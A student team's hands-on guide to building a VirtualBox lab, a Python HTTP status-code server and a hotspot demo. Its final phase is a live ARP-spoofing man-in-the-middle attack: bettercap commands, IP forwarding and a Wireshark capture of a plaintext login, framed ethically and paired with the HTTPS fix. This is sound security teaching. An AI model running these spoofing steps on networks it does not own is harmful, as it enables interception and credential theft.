# Rally Race-Control — Complete Build Guide (hands-on, outside VS Code)

This is the **do-it-yourself field manual** for building the whole project with your hands:
VirtualBox, terminals inside the VMs, the phone hotspot, Wireshark, and bettercap. The
code already exists in the repo (`server.py`, `test_all.sh`, the `tests/` suite). Your job
is the *infrastructure and the demo* — the parts a code editor can't do for you.

**Golden rule (overrides everything):** The network gate is pass/fail for *being allowed to
present at all*. No HTTP server, no attack, and no slide is worth one minute until three
machines can ping each other **and** reach the internet. **Build the network first.
Screenshot it. Only then write/run code.**

---

## 0. The grading ladder — exactly what each tier needs

The grade is **cumulative**: each tier includes everything below it. You climb; you don't pick.

| Tier | What it requires | What "done" looks like |
|------|------------------|------------------------|
| 🟥 **FAIL** | Infrastructure not ready by the deadline | You are excluded from presenting. This is the one hard deadline — treat it as sacred. |
| 🟩 **PASS** | Infra ready **+** HTTP server returning **5 required status codes** (build 7: `200`, `400`, `401`, `403`, `404`, `405`, `500`) | From a client, `curl` returns the right code for each scenario, on demand |
| 🟦 **GOOD** | Everything in Pass, **demonstrated on 3 physical PCs** over a **phone hotspot** | Server laptop + two client laptops on one phone's Wi-Fi; same scenarios work machine-to-machine |
| 🟪 **PRESTIGIOUS** | Everything in Good, **plus a live MITM attack** using 3 physical machines | A third laptop silently intercepts traffic and reveals the plaintext login live |

**Also assessed:** a 20-minute presentation to a jury of 2–3, and a **code review** (the jury
reads your code and asks about it). **No UML diagrams required.** Team size **4** — role split
exists, but everyone must understand all three parts.

---

## Tool checklist — install these BEFORE you need them

Do all downloads/installs **while you still have normal internet** (the hotspot is awkward for `apt`).

**On the host laptop (Windows):**
- [ ] **Oracle VirtualBox** (latest 7.x — check *Help → About VirtualBox*; update if older)
- [ ] **Ubuntu Server ISO** (latest LTS) — for the Server VM
- [ ] **Ubuntu Desktop ISO** (latest LTS) — for Client1 (Client2 is cloned, not re-downloaded)
- [ ] Put both ISOs on a **USB stick** so the team shares them instead of each downloading ~9 GB

**Host laptop spec needed:** 16 GB RAM (the 3 VMs use 2+4+4 = 10 GB), Intel/AMD x86-64
(**not** Apple Silicon), 40 GB free disk, **virtualization enabled**. Verify in *Task Manager →
Performance → CPU* → "Virtualization: Enabled". If off, enable **VT-x / AMD-V** in the BIOS.

**On the attacker laptop (Linux), for the Prestigious tier — install before demo day:**
- [ ] `sudo apt update`
- [ ] `sudo apt install -y bettercap wireshark` (ettercap is a fine alternative: `ettercap-graphical`)
- [ ] When Wireshark's installer asks, **allow capture as a non-root user**

---

# PHASE 1 — Build the three VMs (VirtualBox)

> VirtualBox internal networks live **inside one computer**. All three VMs sit on **one host
> laptop** for this phase. Spreading onto real machines happens later (Phase 3), with the hotspot.

## 1.1 Create the Server and Client1

Create Server and Client1 now; **Client2 is cloned from Client1** in step 1.4 (saves a full install).

| Setting | Server | Client1 |
|---|---|---|
| ISO | Ubuntu **Server** | Ubuntu **Desktop** |
| Name / Host name | `Server` | `Client1` |
| Base memory | 2048 MB | **4096 MB** (2 GB freezes the installer) |
| CPUs | 2 | 2 |
| Disk | 20 GB | 25 GB |
| User | `vboxuser` + a password you **write down** (the guide's commands assume this user) |

- [ ] Leave **"unattended install" ticked**, **EFI unticked**, **Guest Additions unticked**.
- [ ] During the Desktop install, **don't close the "Copying files…" window** — it reboots
      itself when done. Move the mouse inside the VM every few minutes so the live session
      doesn't lock. If a screen looks frozen, check whether the `.vdi` file under
      `C:\Users\<you>\VirtualBox VMs\<VM>` is still growing; if it is, wait.

**AZERTY / French keyboard — fix NOW, before any YAML editing (step 2.3):**
Ubuntu defaults to US (QWERTY), which mistypes brackets and colons.
- Server: `sudo loadkeys fr`, then `sudo dpkg-reconfigure keyboard-configuration`, then `sudo setupcon`
- Desktop: *Settings → Keyboard → add French*
- If `sudo` ever says "vboxuser is not in the sudoers file": run `su -`, then
  `usermod -aG sudo vboxuser`, then log out and back in.

## 1.2 Give each VM two network adapters

Power off the VM first, then *Settings → Network*. Do this for **Server and Client1** (Client2
inherits it when cloned):

- [ ] **Adapter 1**: Attached to **NAT** (the default — leave it). Job: internet access.
- [ ] **Adapter 2**: tick **Enable Network Adapter**, Attached to **Internal Network**,
      Name = `intnet` (**lowercase, exact, no spaces, no trailing space**).

> ⚠️ **The #1 cause of failed pings** is a typo in this name. `intnet` on one VM and `Intnet`
> or `intnet ` (trailing space) on another puts them on two different switches that can never
> meet. **Copy it identically on all three.**

**Why two adapters?** (A near-certain jury question.)

| Adapter | Type | Interface | Job | Can VMs see each other? |
|---|---|---|---|---|
| Adapter 1 | **NAT** | `enp0s3` | Internet (updates, packages) | **No** — each VM sits behind its own private NAT |
| Adapter 2 | **Internal Network** (`intnet`) | `enp0s8` | Private rally LAN — VM-to-VM | **Yes** |

NAT gives every VM the same `10.0.2.15`, which is why VMs **can't** reach each other over NAT —
VM-to-VM traffic must use the internal network (`enp0s8`).

## 1.3 Turn on DHCP for the internal network (host, PowerShell)

The internal network has **no DHCP by default**, so `enp0s8` would get no address. Create one
**once**, on the host, with **all VMs powered off**. Open PowerShell and run (one line):

```powershell
& "C:\Program Files\Oracle\VirtualBox\VBoxManage.exe" dhcpserver add `
  --network=intnet --server-ip=192.168.100.1 --netmask=255.255.255.0 `
  --lower-ip=192.168.100.101 --upper-ip=192.168.100.200 --enable
```

No output = success. "already exists" = it was set up before — nothing to fix.

Then start Server and Client1, open a terminal on each, and check the internal interface:

```bash
ip a show enp0s8      # expect: inet 192.168.100.1xx/24
```

If no address appears after a minute: on a Desktop client toggle the second wired connection
off/on in *Settings → Network*; on the Server run `sudo reboot`.

## 1.4 Clone Client2 from Client1

Power off Client1. Right-click it → **Clone**. Name `Client2`.
- [ ] **MAC Address Policy: Generate new MAC addresses for all adapters** (critical — identical
      MACs make both clients look like one machine and DHCP collides).
- [ ] Choose **Full clone**, current machine state.

Then give the clone its **own identity** so it isn't a second "Client1". On Client2:

```bash
sudo hostnamectl set-hostname Client2
sudo sed -i 's/\bClient1\b/Client2/g' /etc/hosts
sudo rm -f /etc/machine-id /var/lib/dbus/machine-id
sudo systemd-machine-id-setup
sudo reboot
```

Ignore the "unable to resolve host Client2" warning after line 1 — line 2 is the fix. After
reboot the prompt shows `vboxuser@Client2`, and `ip a` shows a **different** `192.168.100.1xx`
than Client1.

## 1.5 Give the Server a fixed address (netplan)

The server must always sit at the same address so clients can find it. On the **Server**:

```bash
sudo nano /etc/netplan/60-intnet.yaml
```

Type exactly this — **spaces only, never tabs**:

```yaml
network:
  version: 2
  ethernets:
    enp0s8:
      dhcp4: false
      addresses: [192.168.100.10/24]
```

Save (Ctrl+O, Enter) and exit (Ctrl+X), then apply and verify:

```bash
sudo chmod 600 /etc/netplan/60-intnet.yaml
sudo netplan apply
ip a show enp0s8      # expect: inet 192.168.100.10/24, valid_lft forever
```

If the old DHCP `.1xx` address still shows too, `sudo reboot` and re-check.

---

# PHASE 2 — The ping matrix (THE FRIDAY GATE)

This is your **proof of infrastructure** and the hard deadline. Start all three VMs.

## 2.1 Confirm internet on each (NAT / Adapter 1)

On **each** VM:

```bash
ping -c 4 google.com      # or: ping -c 2 8.8.8.8
```

Success = `64 bytes from …` and `0% packet loss`.

## 2.2 Fill in the 3×3 ping matrix (intnet / Adapter 2)

On each VM, note its `enp0s8` address with `ip a`. Then from each VM ping the other two over
the internal network (`-c 4` stops after four pings, so no Ctrl+C needed):

```bash
ping -c 4 <target-ip>
```

Fill every cell — **six successful pings total**:

| from ↓ / to → | Server (.10) | Client1 | Client2 |
|---|:---:|:---:|:---:|
| **Server** | — | ping ✓ | ping ✓ |
| **Client1** | ping ✓ | — | ping ✓ |
| **Client2** | ping ✓ | ping ✓ | — |

`Destination Host Unreachable` means `enp0s8` has no address or the `intnet` name differs —
re-check steps 1.2 and 1.3.

## 2.3 Take screenshots AND a snapshot

- [ ] Screenshot `ip a` on each VM (shots `01` in `docs/screenshot-checklist.md`).
- [ ] Screenshot the completed ping matrix (all six pings succeeding).
- [ ] Power off each VM and take a VirtualBox **snapshot** named `Network working`
      (*Snapshots tab → Take*). If anything breaks later, you restore in seconds instead of
      rebuilding. This habit saves more labs than any other single tip.

### ✅ FRIDAY GATE CHECKPOINT — all six must be true
- [ ] Three VMs exist: Server, Client1, Client2
- [ ] Each has Adapter 1 = NAT and Adapter 2 = `intnet`
- [ ] Server is fixed at `192.168.100.10/24`; both clients have `.1xx` addresses
- [ ] Every VM reaches the internet (`ping google.com`)
- [ ] All six VM-to-VM pings succeed (the matrix above)
- [ ] Screenshots saved of the matrix and each `ip a`, plus a snapshot per VM

**When all six are ticked, you are allowed to present. Now, and only now, run the server.**

---

# PHASE 3 — Run the graded server (PASS tier)

The server is already written: `server.py` at the repo root (standard library only, no install).

## 3.1 Get the files onto the Server VM and run it

- [ ] Copy `server.py` and `test_all.sh` onto the **Server** VM (USB, shared folder, or `git clone`).
- [ ] Confirm Python 3 is present: `python3 --version`
- [ ] Run it:

```bash
python3 server.py
# Race-control listening on http://0.0.0.0:8080
```

> The server binds to `0.0.0.0` (**all interfaces**) so LAN clients can reach it. Binding to
> `127.0.0.1` would be the classic "works on my machine" trap — only the server itself could connect.

## 3.2 Open the firewall (if active)

If Ubuntu's firewall (`ufw`) is on, clients will **hang with no error** until you allow the port:

```bash
sudo ufw allow 8080/tcp      # only needed if ufw is enabled
```

## 3.3 Test every scenario from a client

From **Client1** (a *different* VM than the server — never `localhost`), run the harness:

```bash
chmod +x test_all.sh          # once
./test_all.sh 192.168.100.10
```

It prints a tidy table of all 7 codes landing correctly. Then spot-check at least one by hand
with `curl -i` (the `-i` shows the status line — that's what makes the code visible in screenshots):

```bash
SRV=http://192.168.100.10:8080

curl -i $SRV/riders/7                                              # 200 OK — rider exists
curl -i $SRV/riders/999                                            # 404 — no such rider
curl -i -X POST --data 'oops' $SRV/login                          # 400 — malformed JSON
curl -i -X POST --data '{"username":"official","password":"x"}' \
     $SRV/login                                                    # 401 — wrong credentials
curl -i $SRV/admin                                                 # 401 — no token
curl -i -H "Authorization: Bearer token-rider7" $SRV/admin        # 403 — logged in, not admin
curl -i -X DELETE $SRV/health                                      # 405 — wrong verb
curl -i $SRV/crash                                                 # 500 — deliberate crash
```

## 3.4 Run the automated regression suite

On whatever machine has the repo (no VM needed — real sockets, nothing mocked):

```bash
python -m unittest discover -s tests
```

This catches a logic regression in seconds instead of during a live demo. It's a sanity check,
**not** a substitute for the real `curl`/Wireshark evidence the jury grades.

### ✅ PASS CHECKPOINT
- [ ] Server runs on the Server VM, listening on `0.0.0.0:8080`
- [ ] At least 5 distinct status codes return correctly from a **client** (not localhost)
- [ ] Firewall allows 8080 (or is disabled)
- [ ] You have `curl -i` screenshots of each code (PASS section of `docs/screenshot-checklist.md`)

---

# PHASE 4 — Go physical: three real laptops (GOOD tier)

Drop the VMs and prove the same thing on three real laptops joined by a phone hotspot. The
phone's hotspot now plays every role the host laptop played before — **switch, router, and DHCP
server all at once**.

## 4.1 Test the hotspot THIS WEEK (client isolation can sink Good AND Prestigious)

Many phone hotspots (especially some iPhones and carrier-locked Androids) enable **client/AP
isolation**, which blocks connected devices from talking to *each other* — they reach the
internet but can't ping one another. That silently breaks both the Good demo and the attack.

- [ ] Put three laptops on one phone, find their IPs, confirm they can **ping each other**.
- [ ] If they can't, try a different phone. Most stock Android hotspots allow it — **have a
      backup phone ready.**

## 4.2 Setup, step by step

1. [ ] Turn on the hotspot and join all three laptops. **Turn off any other network** (Ethernet,
       other Wi-Fi) so there's no ambiguity about which interface is in play.
2. [ ] Find each laptop's IP. Linux: `ip a` (look for the `wlan0` / `wlp*` address, usually
       `192.168.43.x` or `10.x`). Windows: `ipconfig`. **Note the server laptop's IP — call it `SERVER_IP`.**
3. [ ] Run the server on Laptop A exactly as before: `python3 server.py` (still binds `0.0.0.0:8080`).
4. [ ] **Open the firewall on the server laptop** (see the warning below).
5. [ ] From Laptops B and C: `./test_all.sh SERVER_IP` or `curl -i http://SERVER_IP:8080/riders/7`.

> ⚠️ **The firewall will eat your afternoon if you forget it.** The server *laptop's* firewall
> blocks incoming `8080` by default, so clients just hang with no error.
> - **Linux server:** `sudo ufw allow 8080/tcp` (or `sudo ufw disable` for the demo)
> - **Windows server:** allow Python through Windows Defender Firewall for **Private** networks,
>   or temporarily turn the firewall off for the demo. The first time Python listens, Windows
>   usually pops a prompt — click **Allow**.

## 4.3 Prove it, and keep the evidence

Screenshot the same status-code table, now showing the **hotspot IP** instead of `192.168.100.10`.
That one difference — a real wireless address — distinguishes your Good evidence from your Pass
evidence. Also screenshot `ip a` on all three laptops so the jury sees three distinct real machines.

### ✅ GOOD CHECKPOINT
- [ ] Three physical laptops on one phone hotspot, able to ping each other (isolation OFF)
- [ ] Server runs on Laptop A; its firewall allows 8080
- [ ] Laptops B and C get the correct status codes over the hotspot
- [ ] Screenshots show the real wireless IPs

---

# PHASE 5 — The MITM attack (PRESTIGIOUS tier)

Three physical machines: the **server (A)**, the **victim (B)**, and the **attacker (C)**. The
attacker ARP-spoofs its way between B and the server, forwards traffic so nothing looks wrong,
and captures the victim's plaintext login.

> 🛡️ **Ethics & scope — say this to the jury, and mean it.** You attack **only** your own
> machines, on **your own isolated hotspot**, as a controlled demonstration. ARP spoofing
> against networks or people you don't own is illegal in Tunisia and almost everywhere else.
> The educational point is defensive: you show the weakness precisely so you can explain the
> fix (HTTPS). Opening with this sentence is what separates a security engineer from an attacker.

## 5.1 Gather the three facts you need

On the hotspot, note these (use `ip a` and `ip neigh`):

| Value | How to get it | Example |
|---|---|---|
| **Server IP (A)** | `ip a` on the server | `192.168.43.10` |
| **Victim IP (B)** | `ip a` on the victim | `192.168.43.50` |
| **Attacker's interface (C)** | `ip a` on the attacker | `wlan0` |

## 5.2 Step 1 — turn on IP forwarding (stay invisible)

So the victim's traffic still reaches the server through you, and the connection never breaks
(this is what turns a DoS into a silent interception):

```bash
sudo sysctl -w net.ipv4.ip_forward=1
# net.ipv4.ip_forward = 1
```

## 5.3 Step 2 — start the capture (Wireshark)

Open Wireshark on `wlan0`. Type this display filter so the demo is readable, then start capturing:

```
http and ip.addr == 192.168.43.10
```

(Replace with your real server IP.) Wireshark → select `wlan0` → type the filter in the bar → start.

## 5.4 Step 3 — ARP spoof with bettercap

```bash
sudo bettercap -iface wlan0
```

Inside the bettercap prompt:

```
set arp.spoof.targets 192.168.43.50      # the victim (B)
set arp.spoof.internal true
arp.spoof on                             # start lying to B and the server
net.sniff on                             # bettercap's own sniffer (optional; Wireshark is clearer)
```

bettercap now tells the victim "the server's IP is at **my** MAC" and tells the server "the
victim's IP is at **my** MAC" — both directions route through C.

*(ettercap equivalent: Unified sniffing on `wlan0`, add B and the server as Target 1 / Target 2,
then MITM → ARP poisoning.)*

## 5.5 Step 4 — the victim logs in, you watch it happen

On the **victim (B)**, do exactly what a race official would — log in to race-control:

```bash
curl -X POST --data '{"username":"official","password":"rally2026"}' \
     http://192.168.43.10:8080/login
```

In Wireshark on the attacker, the `POST /login` appears. **Right-click it → Follow → HTTP Stream.**
The request body is right there in the clear:

```
POST /login HTTP/1.1
Host: 192.168.43.10:8080
Content-Length: 48

{"username":"official","password":"rally2026"}    ← stolen, in plaintext
```

> **That is the whole attack.** No cracking, no decryption. Because the login crossed the wire
> as plain HTTP, the credentials were simply readable. This is the screenshot that earns the
> Prestigious tier — the official's username and password, captured on a third machine that was
> never supposed to see them, **while the victim's own login still succeeded normally.**

## 5.6 Clean up, then explain the fix

```
# in bettercap:
arp.spoof off      # stop; this also restores the victim's ARP table
quit
```

```bash
# on the attacker, turn forwarding back off:
sudo sysctl -w net.ipv4.ip_forward=0
```

Confirm the victim's ARP table recovers (`ip neigh` on the victim).

**The closing argument (this is what the top grade rewards):** Switching the server to **HTTPS**
defeats this exact attack. The attacker can still sit in the middle, but TLS encrypts the body,
so the captured `POST /login` would be unreadable ciphertext. TLS also authenticates the server,
so the spoof would trigger a certificate warning on the victim. **You demonstrated the
vulnerability and you can name and justify the defence** — that complete arc is the difference
between "a cool hack" and "a security analysis".

### ✅ PRESTIGIOUS CHECKPOINT
- [ ] Three physical machines: server, victim, attacker, on the hotspot
- [ ] IP forwarding on; ARP spoof running; victim's connection still works (interception, not DoS)
- [ ] Wireshark capture shows the victim's plaintext credentials from the attacker machine
- [ ] You can state the fix (HTTPS/TLS) and why it works
- [ ] Everything cleaned up and restored afterward

---

# PHASE 6 — Lock it down before presenting

1. [ ] You already took a `Network working` snapshot (Phase 2). Take another after Pass works.
2. [ ] **Pre-record a short screen capture** of the full working demo (server → 7 scenarios →
       MITM capture) as a fallback video. Live demos fail at the worst moment — protect yourself.
3. [ ] Keep a terminal with every command **already typed (not yet run)** so you're not fumbling
       under pressure — arrow-up through them.
4. [ ] Decide in advance **who drives the keyboard** for each block.
5. [ ] **Test the hotspot in the actual room** if you can — Wi-Fi behaves differently in a crowded hall.

---

# PHASE 7 — Presentation, code review & team plan

## 7.1 The slide deck (aim for 6, text-sparse — diagrams and screenshots do the talking)

| # | Slide | What's on it |
|---|---|---|
| 1 | Title & team | Project name, the rally theme in one line, three names, target tier |
| 2 | Architecture | The two-adapter VM diagram **and** the three-laptop hotspot diagram. No UML — a topology sketch |
| 3 | The HTTP server | The 7-scenarios table with status codes, and one `curl -i` screenshot |
| 4 | Live demo pointer | A single slide that says "Live demo" — you switch to terminals here |
| 5 | The MITM attack | The before/after ARP diagram and the captured-password screenshot |
| 6 | Why it worked & the fix | Plain HTTP leaked it; HTTPS/TLS stops it. One or two sentences each. Your strongest slide |

## 7.2 The 20-minute demo script

| Time | Segment | Who leads / what happens |
|---|---|---|
| 0–3 min | Title, context & architecture (slides 1–2) | Member 4 opens (title/team/target tier); Member 1 covers the network that was built |
| 3–6 min | HTTP server walkthrough (slide 3) | Member 2: the routes, 401 vs 403, a brief look at the code |
| 6–12 min | **Live demo** (slide 4) | Member 2 drives `test_all.sh` + hand `curl -i` across the laptops; Member 1 confirms network/firewall |
| 12–17 min | **MITM attack** (slide 5) | Member 3 delivers the ethics banner and operates the spoof; Member 4 narrates the Wireshark capture |
| 17–19 min | Why it worked & the fix (slide 6) | Member 4 leads the HTTPS conclusion; whole team |
| 19–20 min | Buffer | Questions / a retry. Always leave this |

## 7.3 Who owns what (ownership and deadlines, not walls)

| Member | Owns | Responsible for |
|---|---|---|
| **Member 1 — Infrastructure & Networking** | The Friday gate | 3 VMs, two adapters each, DHCP, static server IP, the ping matrix; later the hotspot, each laptop's IP, firewall rules on every machine, and the hotspot client-isolation test + backup phone. If the network is down, nothing else can be shown. Writes slide 2. |
| **Member 2 — HTTP Server & Code Review** | The Pass tier & the code review | `server.py`, all 7 scenarios, `test_all.sh`, the `tests/` suite + CI. Leads the code-review discussion. Writes slide 3. |
| **Member 3 — Attack Operator** | The Prestigious tier (offense) | Runs the live MITM: ARP spoof (bettercap/ettercap), IP forwarding, cleanup/restore, and delivers the ethics banner out loud. Co-writes slide 5. |
| **Member 4 — Capture, Evidence & Presentation** | The Prestigious tier (analysis) + the deck | Runs Wireshark and narrates the Follow-HTTP-Stream reveal; owns ALL screenshots and the `ping-matrix`/`screenshot-checklist` files; records the fallback video; builds the deck from the outline; keeps time in the 20 min; runs the optional dashboard if used. Writes slides 1 and 6, co-writes slide 5. |

**Rule for the review:** *never let one person answer everything.* Each of the four must be able
to speak to every part at least shallowly.

## 7.4 Likely jury questions (rehearse these)

| Question | Short answer |
|---|---|
| Why does each VM have two network adapters? | NAT for internet, `intnet` for VM-to-VM |
| Why do all VMs show `10.0.2.15`? | Each sits behind its own private NAT translation |
| Difference between 401 and 403? | 401 = "I don't know who you are" (unauthenticated); 403 = "I know you and you still can't" (forbidden) |
| How does the attacker get in the middle? | ARP spoofing — ARP has no authentication, any answer is believed |
| Why didn't the victim notice? | IP forwarding keeps the traffic flowing to the real server |
| Why was the password readable? | HTTP is plaintext — no encryption |
| How would you prevent the attack? | HTTPS/TLS encrypts the body and authenticates the server |
| Why port 8080 and not 80? | Ports under 1024 are privileged (need root); 8080 runs as a normal user |
| What does `/24` mean? | First 24 bits are the network, last byte is the host |
| Why bind `0.0.0.0` and not `127.0.0.1`? | Listen on all interfaces so LAN clients can connect |
| Where exactly does the 403 happen? | In `_admin()`, the `role != "admin"` branch |
| How is a crash turned into a 500? | The `handle_one_request` wrapper catches exceptions |

---

# APPENDIX A — When something breaks

| Symptom | Likely cause & fix |
|---|---|
| VMs ping Google but not each other | `enp0s8` has no IPv4 (recheck DHCP 1.3 / static 1.5), or the `intnet` name differs between VMs (1.2) |
| Both clients get the same IP | Clone kept Client1's MAC or machine-id — redo the clone-identity steps (1.4) |
| Client `curl` just hangs, no error | Firewall blocks 8080 — `sudo ufw allow 8080/tcp` (Linux) or allow Python in Windows Firewall |
| Server starts but client "connection refused" | Server bound to `127.0.0.1` instead of `0.0.0.0`, or wrong IP/port in the URL |
| Laptops can't ping each other on hotspot | Client isolation is on — use a different phone (4.1) |
| ARP spoof runs but no traffic captured | IP forwarding off (5.2), wrong interface in Wireshark, or ARP cache not poisoned yet — give it a few seconds |
| Victim loses all connectivity during attack | IP forwarding off — it's a DoS, not a MITM. Turn it on (5.2) |
| VM shows "Aborted" / green turtle | Hyper-V conflict — disable Hyper-V + Memory Integrity, reboot; or lower RAM |
| "Can't overwrite machine folder" | Old VM folder left on disk — delete it under `VirtualBox VMs\` and clear the stale disk in the Virtual Media Manager |
| YAML brackets/colons wrong (AZERTY) | Keyboard layout — fix before editing netplan (1.1) |

# APPENDIX B — Command cheat-sheet

| Command | What it does |
|---|---|
| `ip a` | Show all interfaces and their IPs |
| `ip a show enp0s8` | Show just the internal-network interface |
| `ip neigh` | Show the ARP table (IP↔MAC map) |
| `ping -c 4 <ip>` | Send 4 pings and stop |
| `curl -i http://<ip>:8080/path` | HTTP request, show status line + headers |
| `curl -X POST --data '{...}' <url>` | POST with a JSON body |
| `curl -H "Authorization: Bearer <t>" <url>` | Send an auth token |
| `python3 server.py` | Start the race-control server |
| `sudo ufw allow 8080/tcp` | Open the server port in the Linux firewall |
| `sudo sysctl -w net.ipv4.ip_forward=1` | Enable packet forwarding (attacker) |
| `sudo bettercap -iface wlan0` | Start the MITM toolkit on the Wi-Fi interface |
| `sudo netplan apply` | Apply the server's static-IP config |

---

**One last thing:** You're graded on a ladder — infrastructure, then HTTP, then real machines,
then the attack. **Climb it in order and lock each rung with a screenshot** before reaching for
the next. A solid Pass in hand beats a half-built Prestigious that fell apart on demo day. Build
the floor before you build the roof — and good luck in the desert.
